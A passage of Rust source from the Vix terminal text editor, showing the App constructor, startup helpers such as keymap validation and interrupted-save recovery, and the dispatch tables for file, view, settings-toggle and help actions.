    /// apply the saved theme, theme menu, and time zone. Extracted from
    /// [`App::new`] so the constructor stays within the line limit.
    fn build_core(root: &Path, settings: &Settings) -> (Editor, Messages, crate::lsp::Lsp) {
        // Apply the saved theme before building any editor so the first buffer is
        // styled correctly. A theme value that is not a built-in mode is treated
        // as the name of a custom JSON theme. Scanned once (T122: the themes
        // directory scan is real filesystem I/O) and reused for the View →
        // Theme submenu below, rather than scanning twice on the startup path.
        let available_themes = Self::available_custom_themes();
        Self::apply_saved_theme_from(&Self::effective_theme(settings), &available_themes);
        // Populate the View → Theme submenu with the available theme names before
        // the menu bar is first rendered.
        let theme_names = crate::theme_model::theme_names(&available_themes);
        crate::menu::set_theme_names(theme_names);
        crate::menu::set_action_filter(crate::capability::is_available);
        // Apply the saved time zone so the clock panel and status bar use it.
        // An unknown/stale saved name is fine to ignore here: `set_active`
        // just leaves the zone at its UTC default in that case.
        let _ = crate::time_zone_model::set_active(&settings.time_zone);
        let mut flags = crate::editor::Flags::empty();
        flags.set(
            crate::editor::Flags::LINE_NUMBERS,
            settings.gutter.line_numbers,
        );
        flags.set(
            crate::editor::Flags::RELATIVE_LINE_NUMBERS,
            settings.gutter.relative_line_numbers,
        );
        flags.set(
            crate::editor::Flags::SHOW_WHITESPACE,
            settings.gutter.show_whitespace,
        );
        flags.set(
            crate::editor::Flags::SOFT_WRAP,
            settings.editor_visual.soft_wrap,
        );
        let mut editor = Editor::new(flags, settings.indent_string());
        for tab in &mut editor.tabs {
            tab.editor.set_auto_pair(settings.typing.auto_pair);
            tab.editor
                .set_rainbow_brackets(settings.editor_visual.rainbow_brackets);
            tab.editor
                .set_relative_line_numbers(settings.gutter.relative_line_numbers);
        }
        let mut messages = Messages::default();
        messages.advice(t!("msg.welcome").to_string());
        messages.info(t!("msg.welcome_hint").to_string());

        let lsp = crate::lsp::Lsp::new(
            settings.subsystems.lsp_enabled,
            settings.lsp_servers.clone(),
            &[root.to_path_buf()],
        );
        (editor, messages, lsp)
    }

    /// Build an app rooted at `root` using the given `settings`.
    ///
    /// The active locale and theme should already be applied by the caller
    /// (see `main`); the theme is (re)applied here so the first buffer is styled
    /// correctly, and the welcome messages are produced in the current locale.
    #[must_use]
    // The App struct has ~160 fields; this constructor is one irreducible struct
    // literal that rustfmt lays out one field per line, so it necessarily exceeds
    // the pedantic 100-line limit. Splitting it would require grouping fields into
    // sub-structs, rippling `self.field` accesses across the whole crate. A single
    // targeted expect keeps the rest of the pedantic gate intact.
    #[expect(
        clippy::too_many_lines,
        reason = "irreducible ~160-field struct initializer"
    )]
    pub fn new(root: PathBuf, settings: Settings) -> Self {
        // Seed the in-memory palette recents from the persisted list.
        let command_recents = settings.command_recents.clone();
        let (mut editor, messages, lsp) = Self::build_core(&root, &settings);
        editor.max_text_bytes =
            Self::max_text_bytes(&settings, crate::large_file::Thresholds::default());
        editor.read_only_paths =
            vix_fileops::PathPatterns::new(&settings.editor_behavior.read_only_paths);

        let mut app = App {
            stall: crate::stall::StallState::default(),
            explorer: Explorer::new(root.clone()),
            workspace_folders: vec![root.clone()],
            root,
            editor,
            messages,
            menu: Menu {
                ai_hidden: !settings.ai_enabled(),
                ..Menu::default()
            },
            palette: None,
            search: None,
            query_replace: None,
            ex_confirm: None,
            structural_replace: None,
            pending_structural: (false, None),
            node_expansions: Vec::new(),
            workspace_search: None,
            hierarchy: None,
            jump: None,
            prompt: None,
            paste: None,
            confirm: None,
            save_as_overwrite: None,
            project_env_source: None,
            project_env_label: None,
            project_env_extra: String::new(),
            script_trust: None,
            script_trust_opened_at: None,
            lsp_probe: None,
            builtin_lsp: None,
            project_settings: None,
            replace_confirm: None,
            replace_review: None,
            wgrep_baseline: None,
            wgrep_confirm: None,
            wgrep_review: None,
            wgrep_pending_edits: Vec::new(),
            dir_edit: None,
            dir_edit_confirm: None,
            unsaved: None,
            after_unsaved: None,
            unsaved_discarded: Vec::new(),
            spell_suggest: None,
            context_menu: None,
            git_panel: None,
            git_panel_scope: crate::git::PathScope::Repository,
            #[cfg(feature = "git")]
            git_grep_scope: None,
            chooser: None,
            info: None,
            edit: None,
            git_log: None,
            git_graph: None,
            git_rebase: None,
            git_merge: None,
            oc: None,
            im: im::ImState::new(&settings),
            im_dialog: None,
            pending_matcher: None,
            task_scan: None,
            task_problems: crate::tasks::matcher::ProblemList::default(),
            #[cfg(feature = "script")]
            script_runtime: vix_script::Runtime::new(),
            #[cfg(feature = "script")]
            scripts: Vec::new(),
            key_overrides: std::collections::HashMap::new(),
            #[cfg(feature = "script")]
            plugin_paths: None,
            #[cfg(feature = "script")]
            pending_script_prompt: None,
            clipboard_ring: Vec::new(),
            diff_view: None,
            file_browser: None,
            pending_capture: None,
            capture_review: None,
            edit_bytes_file: None,
            large_file: None,
            pdf: pdf::State::default(),
            db: None,
            qrcode: None,
            x11_panel: None,
            theme_editor: None,
            theme_editor_baseline: None,
            undo_tree: None,
            todo_tree: None,
            hl7_panel: None,
            #[cfg(feature = "http")]
            hl7_rx: None,
            #[cfg(feature = "http")]
            hl7_endpoint: String::new(),
            #[cfg(feature = "http")]
            hl7_send_options: crate::hl7::net::SendOptions::default(),
            fhir_bundle: None,
            choice_list: None,
            code_action_intent: ide_parity::CodeActionIntent::default(),
            #[cfg(feature = "git")]
            commit_cleanup: None,
            peek_pending: false,
            palette_everywhere: false,
            lsp_symbols_from: None,
            local_history_root: None,
            hot_exit: hot_exit::HotExitState::default(),
            fhir_last: None,
            fhir_rows: None,
            fhir_retention: crate::editor::Retention::Ordinary,
            #[cfg(feature = "http")]
            fhir_rx: None,
            #[cfg(feature = "http")]
            fhir_net: fhir_http::FhirNet::default(),
            #[cfg(feature = "http")]
            http_rx: None,
            #[cfg(feature = "http")]
            http_pending_name: None,
            #[cfg(feature = "http")]
            http_named: std::collections::HashMap::new(),
            #[cfg(feature = "http")]
            http_consented: std::collections::HashSet::new(),
            #[cfg(feature = "http")]
            http_consent_pending: None,
            #[cfg(feature = "http")]
            http_consent_once: None,
            cowork: cowork_state::State::default(),
            jupyter: jupyter_state::State::default(),
            html_panel: None,
            dashboard: None,
            dashboard_rx: None,
            dashboard_cancel: None,
            outline: None,
            conflict_list: None,
            outline_dock: None,
            outline_dock_key: None,
            welcome: None,
            markdown_preview: None,
            markdown_toc: None,
            snippets: None,
            snippet_library: Vec::new(),
            snippet_library_key: None,
            snippet_session: None,
            pending_snippet_body: None,
            contacts: None,
            vcard: None,
            lsp,
            lsp_synced: std::collections::HashMap::new(),
            lsp_row_origins: Vec::new(),
            #[cfg(feature = "git")]
            inline_blame: inline_blame::InlineBlame::default(),
            #[cfg(feature = "git")]
            git_fetch: git_fetch::GitFetch::default(),
            diag_status: None,
            dap: crate::dap::Dap::new(),
            breakpoints: std::collections::HashMap::new(),
            dap_stopped: None,
            dap_view: crate::dap::view::DebugView::new(),
            dap_edit: debug_panel::DebugEdit::default(),
            visible: Visible::initial(&settings),
            flags: if settings.typing.spellcheck {
                AppFlags::SPELLCHECK
            } else {
                AppFlags::empty()
            },
            test_buffer: Vec::new(),
            test_suite: None,
            test_output: Vec::new(),
            test_mode: test_panel::TestRunMode::Fresh,
            test_selected: 0,
            hover: None,
            completion: None,
            completion_due: None,
            ghost: ghost::GhostState::default(),
            semantic_due: None,
            semantic_requested: None,
            dialog: None,
            color_converter: None,
            unit_converter: None,
            calculator: None,
            regex_tester: None,
            code_actions: None,
            pending_preview: None,
            last_workspace_edit: None,
            code_lenses: code_lens::LensMap::new(),
            doc_extras: doc_links::DocExtrasMap::new(),
            pomodoro: None,
            pomodoro_last_tick: None,
            disk_mtimes: std::collections::HashMap::new(),
            manifest_mtimes: std::collections::HashMap::new(),
            pending_file_op: None,
            watch_scan: lsp_file_ops::WatchState::default(),
            remote: remote_session::RemoteState::default(),
            last_disk_poll: None,
            format_save_pending: None,
            last_auto_save: None,
            frame_requests: 0,
            word_highlight_key: None,
            backlinks_follow_key: None,
            spell_key: None,
            coverage_key: None,
            clip: Vec::new(),
            nav_history: Vec::new(),
            bookmarks: Vec::new(),
            bookmarks_loaded_for: None,
            changelists: crate::git::Changelists::new(),
            #[cfg(feature = "git")]
            changelists_loaded_for: None,
            #[cfg(feature = "git")]
            changelist_new_moves: None,
            nav_idx: 0,
            picker: None,
            image_probe: None,
            zen_saved: None,
            macro_state: MacroState::Idle,
            macro_keys: Vec::new(),
            complete_session: None,
            rename_at: None,
            #[cfg(feature = "ai")]
            ai_instruction_target: None,
            stored_org_link: None,
            agenda_restriction: None,
            src_edit: None,
            notebook: None,
            notebook_cell: None,
            table_rectangle_clip: None,
            emacs_chord: EmacsChord::None,
            table_chord: None,
            pending_link_target: None,
            expand_selection_dir: None,
            linked_ranges: None,
            git_branch: None,
            git_status: Vec::new(),
            #[cfg(feature = "git")]
            git_head_cache: std::collections::HashMap::new(),
            #[cfg(feature = "git")]
            git_gutter_cache_key: None,
            #[cfg(feature = "git")]
            git_gutter_base_cache: std::collections::HashMap::new(),
            #[cfg(feature = "git")]
            review: None,
            sticky_scan: std::cell::RefCell::new(None),
            crumb_scan: std::cell::RefCell::new(None),
            coverage: None,
            speller: None,
            speller_locale: None,
            speller_error: None,
            bottom_dock: crate::bottom_dock::BottomDock::with_scrollback(settings.scrollback),
            bottom_hscroll: 0,
            explorer_hscroll: 0,
            messages_hscroll: 0,
            calendar: crate::calendar::Calendar::new(),
            clock: crate::clock::Clock::new(),
            help: None,
            keybinding_editor: None,
            pending_rebind_action_id: None,
            focus: Focus::Editor,
            status: t!("status.ready").to_string(),
            kept_status: String::new(),
            layout: Layout::default(),
            terminal_caps: crate::term_caps::TerminalCaps::default(),
            settings,
            settings_path: None,
            session_path: None,
            terminal_shell: None,
            file_index: Vec::new(),
            file_index_state: file_index::FileIndexState::Complete,
            file_index_folders: Vec::new(),
            file_index_job: None,
            scan_memo: std::sync::Arc::default(),
            workspace_search_job: None,
            workspace_search_generation: 0,
            workspace_search_timing: None,
            git_refresh_job: None,
            git_refresh_wanted: false,
            git_slow_status: git_refresh::SLOW_GIT_STATUS,
            git_fsmonitor_hinted: std::collections::HashSet::new(),
            open_thresholds: crate::large_file::Thresholds::default(),
            palette_origin: None,
            palette_file_scope: None,
            palette_files_override: None,
            palette_history: palette::QueryHistory::new(),
            picker_memory: command_palette::PickerMemory::default(),
            picker_preview_cache: None,
            project_command_cache: crate::tasks::lifecycle::LifecycleCommands::default(),
            project_history: ProjectHistory::default(),
            project_last_command: None,
            project_last_run: None,
            pending_project_command: None,
            cmake_segment: String::new(),
            cmake_debug_after_build: None,
            debug_launch_pending: None,
            last_debug_target: None,
            command_recents,
            last_search: None,
            closed_tabs: Vec::new(),
            running_command: None,
            compare: None,
            ai_replace: None,
            #[cfg(feature = "ai")]
            ai_cli_child: None,
            #[cfg(feature = "ai")]
            ai_cli_temp: std::sync::Weak::new(),
            ai_panel: None,
            terminals: crate::terminal::Tabs::default(),
            ai_diff: None,
            #[cfg(feature = "ai")]
            ai_diff_plan: None,
            acp: None,
            acp_parked_panel: None,
            #[cfg(feature = "ai-agents")]
            native_panel: None,
            acp_last_session: None,
            acp_written: std::collections::HashMap::new(),
            theme_preview: None,
            hbar_active: None,
            editor_hmax: 0,
            explorer_hmax: 0,
            messages_hmax: 0,
            bottom_hmax: 0,
            dock_resize: None,
            agenda: None,
            vim_cmd: None,
            vim_pending: None,
            spacemacs_leader: None,
            tutor: None,
            modal_mode: vix_modal::Mode::default(),
            modal_count: vix_modal::Count::default(),
            modal_pending: ModalPending::None,
            modal_pending_find: None,
            vi_search_origin: None,
            modal_pending_operator: None,
            modal_operator_count: 1,
            modal_active_register: None,
            modal_registers: vix_modal::register::Registers::default(),
            modal_unnamed_kind: vix_modal::register::RegisterKind::Char,
            modal_private_unnamed: None,
            modal_curswant: None,
            modal_pending_text_object: None,
            modal_recording: Vec::new(),
            modal_last_change: Vec::new(),
            modal_last_change_insert: Vec::new(),
            modal_recording_seq: None,
            modal_insert_record: None,
            modal_visual_exact: None,
            helix: helix::HelixState::default(),
        };
        app.validate_keymap();
        app
    }

    /// T663: if an earlier in-place save was interrupted, a pre-save copy of
    /// the file is still in the recovery directory; say so in the status line
    /// and offer each copy in the recovery prompt (T865: Restore, Diff,
    /// Discard or decide later).
    ///
    /// Opt-in, like the system clipboard: only `main` calls it, so `App::new`
    /// (and every test that builds an app) never reads the real
    /// `recovery_dir()` of the machine it runs on.
    pub fn notice_interrupted_saves(&mut self) {
        if let Some(dir) = vix_fileops::recovery_dir() {
            self.notice_interrupted_saves_in(&dir);
        }
    }

    /// [`App::notice_interrupted_saves`] for an explicit recovery directory
    /// (what tests point at a temp directory).
    pub fn notice_interrupted_saves_in(&mut self, dir: &std::path::Path) {
        let n = vix_fileops::pending_recoveries(dir).len();
        if n > 0 {
            self.status = t!(
                "status.interrupted_saves",
                count = n,
                dir = dir.display().to_string()
            )
            .to_string();
            self.offer_interrupted_saves(dir);
        }
    }

    /// Report and correct an unrecognized persisted `settings.keymap` once,
    /// at startup (T146) — the only way it can happen at all is a
    /// hand-edited (or otherwise corrupted) `settings.toml`, since
    /// `App::set_keymap` only ever writes an id `vix_keymap_model::by_id`
    /// already accepted. Falls back to Apple, the default keymap, and
    /// leaves the correction unpersisted (a bad on-disk value is worth
    /// reporting, not silently rewriting the user's file for them).
    fn validate_keymap(&mut self) {
        if Keymap::from_id(&self.settings.keymap).is_none() {
            self.messages
                .error(t!("msg.unknown_keymap", id = self.settings.keymap.clone()).to_string());
            self.settings.keymap = "apple".to_string();
        }
    }

    /// On first run, open the welcome screen, then turn the
    /// `show_welcome_dialog` setting off and save immediately so it does not
    /// reappear on the next launch — even if this run never exits cleanly.
    /// Called by `main` after construction; kept out of [`App::new`] so tests
    /// build a clean, overlay-free app.
    pub fn maybe_show_welcome(&mut self) {
        if self.settings.startup.show_welcome_dialog {
            self.welcome = Some(WelcomePanel::open(Self::welcome_lines()));
            self.settings.startup.show_welcome_dialog = false;
            self.store_settings_or_warn();
        }
    }

    /// Open a path given on the command line.
    pub fn open_initial(&mut self, path: &Path) {
        self.open_path(path, false);
    }

    /// Open `content` (piped in on stdin) as an unsaved scratch buffer
    /// (T208's `vix -`) — the exact bytes given, no header line, since the
    /// caller may want to save or otherwise act on precisely what it piped.
    pub fn open_stdin_buffer(&mut self, content: &str) {
        self.editor.new_tab_with_content(content);
        self.focus = Focus::Editor;
        self.status = t!("status.stdin_buffer").into();
    }

    /// Open a new tab holding `content` and return a mutable reference to it.
    #[expect(
        clippy::expect_used,
        reason = "new_tab_with_content unconditionally appends and activates a tab"
    )]
    pub(super) fn new_tab_mut(&mut self, content: &str) -> &mut crate::editor::Tab {
        self.editor.new_tab_with_content(content);
        self.editor
            .active_tab_mut()
            .expect("new_tab_with_content just pushed a tab")
    }

    /// Open `content` as a read-only tab titled exactly `title` (T207: a
    /// commit's diff, or a file's content at some revision) -- a synthetic
    /// `path` (never a real file) is how `Tab::title()` shows arbitrary text;
    /// `read_only` plus `App::save`'s own guard on it keeps `Ctrl+S` from
    /// ever trying to write to that path.
    fn open_readonly_text_tab(&mut self, title: &str, content: &str) {
        let t = self.new_tab_mut(content);
        t.path = Some(PathBuf::from(title));
        t.dirty = false;
        t.read_only = true;
        self.focus = Focus::Editor;
    }

    /// Open a read-only unified-diff overlay comparing `old` and `new`
    /// directly (T208's `--diff` CLI flag) — unlike the Tools → Compare
    /// With File… overlay (which diffs the active buffer against another
    /// file), this never touches the active buffer, so it works the moment
    /// the app starts, with nothing open yet. This is the shape a `git
    /// difftool` driver invokes with (`$LOCAL $REMOTE`); see
    /// `docs/cli/index.md`.
    pub fn open_diff_files(&mut self, old: &Path, new: &Path) {
        let auth = crate::authority::current();
        let read = |p: &Path| {
            auth.read_to_string_guarded(p)
                .map_err(|e| t!("msg.open_failed", error = e).to_string())
        };
        let (old_text, new_text) = match (read(old), read(new)) {
            (Ok(o), Ok(n)) => (o, n),
            (Err(e), _) | (_, Err(e)) => {
                self.messages.error(e);
                return;
            }
        };
        let old_name = old.file_name().map_or_else(
            || old.display().to_string(),
            |n| n.to_string_lossy().into_owned(),
        );
        let new_name = new.file_name().map_or_else(
            || new.display().to_string(),
            |n| n.to_string_lossy().into_owned(),
        );
        let lines = crate::diff_view::build(&old_text, &new_text);
        if lines.is_empty() {
            self.status = t!("status.diff_identical").to_string();
            return;
        }
        self.diff_view = Some(DiffViewState {
            title: format!("{old_name} ↔ {new_name}"),
            lines,
            scroll: 0,
        });
    }

    // ----- action dispatch (menu + palette + shortcuts) ------------------

    /// Dispatch a file / workspace / bookmark action. Returns `true` if `action`
    /// was handled. Extracted to keep [`App::run_action`] within the line limit.
    fn run_file_action(&mut self, action: &str) -> bool {
        match action {
            "file.new" => {
                self.editor.new_tab();
                self.focus = Focus::Editor;
                self.status = t!("status.new_buffer").into();
            }
            "file.scratch" => self.new_scratch_buffer(),
            "file.open" => self.open_file_browser(),
            "file.open_path" => {
                self.prompt = Some(Prompt::new(PromptKind::Open, t!("prompt.open").to_string()));
            }
            "file.open_recent" => self.open_recent_chooser(),
            "file.open_large" => self.open_large_file_prompt(),
            "file.insert_file" => self.open_insert_file_prompt(),
            "file.switch_project" => self.open_workspace_chooser(),
            "workspace.open" => self.prompt_workspace(PromptKind::WorkspaceOpen),
            "workspace.save" => self.prompt_workspace(PromptKind::WorkspaceSave),
            "workspace.add_folder" => self.prompt_workspace(PromptKind::WorkspaceAddFolder),
            "nav.recent_locations" => self.open_location_chooser(),
            "nav.jump" => self.open_jump(),
            "nav.back" => self.nav_back(),
            "nav.forward" => self.nav_forward(),
            "bookmark.toggle" => self.toggle_bookmark(),
            "bookmark.next" => self.bookmark_goto(true),
            "bookmark.prev" => self.bookmark_goto(false),
            "bookmark.list" => self.list_bookmarks(),
            "bookmark.toggle_mnemonic" => self.open_bookmark_mnemonic_prompt(),
            "bookmark.goto_mnemonic" => self.open_bookmark_goto_prompt(),
            a if a.starts_with(bookmarks::GOTO_PREFIX)
                || a.starts_with(bookmarks::TOGGLE_PREFIX) =>
            {
                self.run_bookmark_mnemonic_action(a);
            }
            "file.save" => self.save(),
            "file.save_all" => self.save_all(),
            "file.save_as" => {
                let cur = self
                    .editor
                    .active_tab()
                    .and_then(|t| t.path.clone())
                    .map_or_default(|p| p.display().to_string());
                self.prompt = Some(
                    Prompt::new(PromptKind::SaveAs, t!("prompt.save_as").to_string())
                        .with_input(cur),
                );
            }
            "file.rename" => self.open_rename_prompt(),
            "file.revert" => self.revert_active(),
            "file.reopen_with_encoding" => self.open_encoding_chooser(EncodingAction::Reopen),
            "file.save_with_encoding" => self.open_encoding_chooser(EncodingAction::Save),
            "file.close" => self.request_close_active(),
            "file.close_all" => {
                self.ask_unsaved_before(AfterUnsaved::CloseAll);
            }
            "file.reopen_closed" => self.reopen_closed_tab(),
            "file.quit" => self.request_quit(),
            _ => return false,
        }
        true
    }

    /// Whether `action` may be listed in the menus and the command palette: its
    /// capability is compiled in (T586) and, for an AI action, `ai = "off"`
    /// has not turned AI off at run time (T730).
    #[must_use]
    pub fn action_listed(&self, action: &str) -> bool {
        crate::capability::is_available(action)
            && (self.settings.ai_enabled() || !crate::capability::is_ai_action(action))
    }

    /// With `ai = "off"` (T730), warn that AI is off and return `true` so the
    /// caller stops before any AI request is built or sent. Every AI entry
    /// point checks this: `run_action` for the `ai.*` actions, the generated
    /// commit message, the DB assistant, and the shared spawn core that every
    /// request ends in (defense in depth).
    pub(crate) fn ai_refused(&mut self) -> bool {
        if self.settings.ai_enabled() {
            return false;
        }
        self.messages.warn(t!("msg.ai_off").to_string());
        true
    }

    /// Dispatch a named action (shared by the menu bar, command palette, and
    /// keyboard shortcuts).
    pub fn run_action(&mut self, action: &str) {
        // The stall record names the action an input ran (T921).
        self.stall.note_action(action);
        // An action owned by a capability this build leaves out (T586). Menus and
        // the palette already hide it; this catches the other routes in: a
        // keymap binding, a script's `bind_key`, a typed command.
        if let Some(cap) = crate::capability::Capability::for_action(action)
            && !cap.enabled()
        {
            self.messages
                .warn(t!("msg.capability_missing", name = cap.name()).to_string());
            return;
        }
        // The runtime AI switch (T730): the same routes in, refused the same way.
        if crate::capability::is_ai_action(action) && self.ai_refused() {
            return;
        }
        // An untrusted remote workspace's own code waits for trust (T714).
        if self.remote_trust_blocks(action) {
            return;
        }
        // Go-menu navigation and Org → Contacts live in their own dispatchers
        // (keeps this function within the line limit).
        if self.go_action(action)
            || self.contacts_action(action)
            || self.run_remote_action(action)
            || self.run_textobject_action(action)
        {
            return;
        }
        match action {
            a if self.run_file_action(a) => {}
            a if self.run_edit_action(a) => {}
            a if self.run_motion_action(a) => {}
            a if self.run_multi_cursor_action(a) => {}
            "explorer.filter_include" => {
                let cur = self.explorer.include_filter.clone();
                self.prompt = Some(
                    Prompt::new(
                        PromptKind::ExplorerInclude,
                        t!("prompt.explorer_include").to_string(),
                    )
                    .with_input(cur),
                );
            }
            "explorer.filter_exclude" => {
                let cur = self.explorer.exclude_filter.clone();
                self.prompt = Some(
                    Prompt::new(
                        PromptKind::ExplorerExclude,
                        t!("prompt.explorer_exclude").to_string(),
                    )
                    .with_input(cur),
                );
            }
            a if a.starts_with("view.theme:") => {
                self.set_theme_by_name(a.strip_prefix("view.theme:").unwrap_or_default());
            }
            "view.theme_edit" => self.open_theme_editor(),
            a if a.starts_with("view.locale:") => {
                self.set_locale_by_code(a.strip_prefix("view.locale:").unwrap_or_default());
            }
            a if a.starts_with("view.keymap:") => {
                self.set_keymap(a.strip_prefix("view.keymap:").unwrap_or_default());
            }
            #[cfg(feature = "script")]
            a if a.starts_with("script:") => self.run_script_command(a),
            "tools.calendar" => {
                self.visible.toggle(Visible::CALENDAR);
                // Always open on the present month; navigation is per-session.
                if self.visible.contains(Visible::CALENDAR) {
                    self.calendar.reset();
                }
            }
            a if self.open_edit_surface(a) => {}
            "tools.clock" => {
                self.visible.toggle(Visible::CLOCK);
                if self.visible.contains(Visible::CLOCK) {
                    self.clock.selected = 0;
                }
            }
            a if a.starts_with("view.time_zone:") => {
                self.set_time_zone_by_name(a.strip_prefix("view.time_zone:").unwrap_or_default());
            }
            a if self.run_tools_action(a) => {}
            a if self.run_text_tool_action(a) => {}
            a if self.run_vim_action(a) => {}
            a if self.run_helix_action(a) => {}
            other if self.run_view_action(other) => {}
            #[cfg(feature = "git")]
            other if self.run_git_action(other) => {}
            #[cfg(feature = "jj")]
            other if self.run_jj_action(other) => {}
            other if self.run_oc_action(other) => {}
            other if self.run_im_action(other) => {}
            other if self.run_dap_action(other) => {}
            other if self.run_project_action(other) => {}
            other if self.run_named_action(other) => {}
            other => self
                .messages
                .warn(t!("msg.unknown_action", action = other).to_string()),
        }
    }

    /// Dispatch a view/window, command, AI, tab, help, or `vix.*` action.
    /// Returns `true` if `action` was handled. Extracted from
    /// [`App::run_action`] to keep that function within the line limit.
    fn run_view_action(&mut self, action: &str) -> bool {
        match action {
            "tools.run_command" => self.begin_run_command(),
            "tools.cancel_command" => self.cancel_command(),
            "tools.tasks" => self.open_tasks(),
            #[cfg(feature = "script")]
            "script.run" => self.open_script_chooser(),
            #[cfg(feature = "script")]
            "script.reload" => self.reload_scripts(),
            #[cfg(feature = "script")]
            "script.plugins" => self.open_plugin_chooser(),
            "keybindings.reload" => self.reload_key_overrides(),
            "keybindings.editor" => self.open_keybinding_editor(),
            "tools.test" => self.run_tests(),
            "tools.test_panel" => self.visible.toggle(Visible::TEST_PANEL),
            "tools.test_next_failure" => self.test_next_failure(),
            "tools.test_rerun" => self.test_rerun_selected(),
            "tools.test_output" => self.show_test_output(),
            a if self.run_terminal_action(a) => {}
            "tools.diff" => self.open_compare_prompt(),
            "tools.palette" => self.open_palette(),
            "palette.resume" => self.resume_picker(),
            // The left/right docks are the explorer and message drawers. Both the
            // old action ids and the new dock-named ones route to one method.
            "view.split_vertical" => self.editor.set_split(SplitDir::Vertical),
            "view.split_horizontal" => self.editor.set_split(SplitDir::Horizontal),
            "view.unsplit" => self.editor.unsplit(),
            "view.focus_other_pane" => self.editor.focus_other_pane(),
            "view.toggle_explorer_focus" => self.toggle_focus_explorer_editor(),
            "view.toggle_menu" => self.menu.toggle(),
            "view.line_numbers" | "tools.line_numbers" => self.toggle_editor_line_numbers(),
            "view.relative_line_numbers" => self.toggle_relative_line_numbers(),
            "view.read_only" => self.toggle_read_only(),
            "view.whitespace" => self.toggle_editor_whitespace(),
            "view.soft_wrap" => self.toggle_editor_soft_wrap(),
            "view.left_dock" | "view.explorer" => self.toggle_left_dock(),
            "view.right_dock" | "view.messages" => self.toggle_right_dock(),
            "view.status_bar" => self.toggle_status_bar(),
            "view.zen" => self.toggle_zen(),
            "view.outline_dock" => self.toggle_outline_dock(),
            "view.grow_panel" => self.resize_focused_panel(true),
            "view.shrink_panel" => self.resize_focused_panel(false),
            a if self.run_accessibility_action(a) => {}
            a if self.run_view_settings_toggle(a) => {}
            "view.menu_tooltips" => self.toggle_menu_tooltips(),
            "view.scrollbar" => self.toggle_scrollbar(),
            "view.spellcheck" => self.toggle_spellcheck(),
            "view.auto_pair" => self.toggle_auto_pair(),
            "view.rainbow_brackets" => self.toggle_rainbow_brackets(),
            "view.zoom_in" => self.terminal_zoom(1),
            "view.zoom_out" => self.terminal_zoom(-1),
            "view.zoom_reset" => self.terminal_zoom(0),
            "spell.suggest" => self.open_spell_suggest(),
            a if self.run_ai_action(a) => {}
            a if self.run_compare_action(a) => {}
            a if self.db_action(a) => {}
            "view.bottom_dock" => self.toggle_bottom_dock(),
            "tab.next" => self.editor.next_tab(),
            "tab.prev" => self.editor.prev_tab(),
            _ => return self.run_help_action(action),
        }
        true
    }

    /// The `view.*` actions that toggle one `Settings` bool (and, for
    /// several, also update the status line) — split out of
    /// `run_view_action` to keep it within the pedantic line-count limit
    /// (T149: qualifying each field through its new `Settings` sub-struct
    /// group lengthened these arms enough to tip it over). Returns `true`
    /// if `action` was one of these.
    fn run_view_settings_toggle(&mut self, action: &str) -> bool {
        match action {
            "view.breadcrumbs" => {
                self.visible.toggle(Visible::BREADCRUMBS);
                self.settings.secondary_panels.show_breadcrumbs =
                    self.visible.contains(Visible::BREADCRUMBS);
            }
            "view.trim_on_save" => {
                self.settings.save.trim_trailing_whitespace =
                    !self.settings.save.trim_trailing_whitespace;
            }
            "view.final_newline_on_save" => {
                self.settings.save.ensure_final_newline = !self.settings.save.ensure_final_newline;
            }
            "view.format_on_save" => {
                self.settings.save.format_on_save = !self.settings.save.format_on_save;
                self.status = t!(
                    "status.format_on_save",
                    on = self.settings.save.format_on_save
                )
                .to_string();
            }
            "view.format_on_type" => {
                self.settings.completion.format_on_type = !self.settings.completion.format_on_type;
                self.status = t!(
                    "status.format_on_type",
                    on = self.settings.completion.format_on_type
                )
                .to_string();
            }
            "view.auto_save" => {
                // Off turns on the interval mode; any mode (interval or
                // focus-lost, T628) turns off.
                let behavior = &mut self.settings.editor_behavior;
                behavior.auto_save = if behavior.auto_save.is_on() {
                    crate::settings::AutoSave::Off
                } else {
                    crate::settings::AutoSave::Interval
                };
                self.status = t!("status.auto_save", on = behavior.auto_save.is_on()).to_string();
            }
            "view.sticky_scroll" => {
                self.settings.editor_behavior.sticky_scroll =
                    !self.settings.editor_behavior.sticky_scroll;
                self.status = t!(
                    "status.sticky_scroll",
                    on = self.settings.editor_behavior.sticky_scroll
                )
                .to_string();
            }
            "view.minimap" => {
                self.settings.viewport.show_minimap = !self.settings.viewport.show_minimap;
                self.status =
                    t!("status.minimap", on = self.settings.viewport.show_minimap).to_string();
            }
            "view.highlight_word" => {
                self.settings.editor_visual.highlight_word =
                    !self.settings.editor_visual.highlight_word;
                if !self.settings.editor_visual.highlight_word {
                    self.editor.set_word_marks(Vec::new());
                }
                self.word_highlight_key = None; // force a rebuild on next refresh
                self.status = t!(
                    "status.highlight_word",
                    on = self.settings.editor_visual.highlight_word
                )
                .to_string();
            }
            _ => return false,
        }
        true
    }

    /// Dispatch a help / about / `vix.*` action. Returns `true` if `action` was
    /// handled. Extracted to keep [`App::run_view_action`] within the line limit.
    fn run_help_action(&mut self, action: &str) -> bool {
        match action {
            "help.shortcuts" => self.open_help(),
            "help.welcome" => self.open_welcome(),
            "help.tutorial" => self.open_tutor(),
            "help.whats_new" => self.open_whats_new(),
            "tutor.next_chapter" => self.tutor_next_chapter(),
            "tutor.prev_chapter" => self.tutor_prev_chapter(),
            "tutor.restart_chapter" => self.tutor_restart_chapter(),
            "help.license" | "vix.license" => {
                self.welcome = Some(WelcomePanel::open(Self::license_lines()));
            }
            "help.report_issue" => {
                self.welcome = Some(WelcomePanel::open(Self::report_issue_lines()));
            }
            "help.report_crash" => self.report_crash(),
            "help.privacy" => self.welcome = Some(WelcomePanel::open(Self::privacy_lines())),
            "help.doctor" => {
                let checks = crate::capability::doctor_checks(&self.settings);
                self.welcome = Some(WelcomePanel::open(crate::doctor::format_report(&checks)));
            }
            "vix.settings" => self.open_settings_file(),
            "vix.reload_settings" => self.reload_settings_from_disk(),
            "vix.export_settings" => self.open_export_settings_prompt(),
            "vix.import_settings" => self.open_import_settings_prompt(),
            "vix.about" => {
                self.dialog = Some(Dialog {
                    title: t!("menu.item.vix.about").to_string(),
                    body: format!("Vix {}", env!("CARGO_PKG_VERSION")),
                    editor: None,
                });
            }
            "vix.website" => self.open_text_dialog(
                t!("menu.item.vix.website").to_string(),
                "https://github.com/vixide/vix",
            ),
            "vix.email" => self.open_text_dialog(
                t!("menu.item.vix.email").to_string(),
                "joel@joelparkerhenderson.com",
            ),
            _ => return false,
        }
        true
    }

    /// Dispatch a `project.*`/`project.subproject.*` action (the
    /// `vix-tasks` wiring). Returns `true` if `action` was handled.
    fn run_project_action(&mut self, action: &str) -> bool {
        match action {
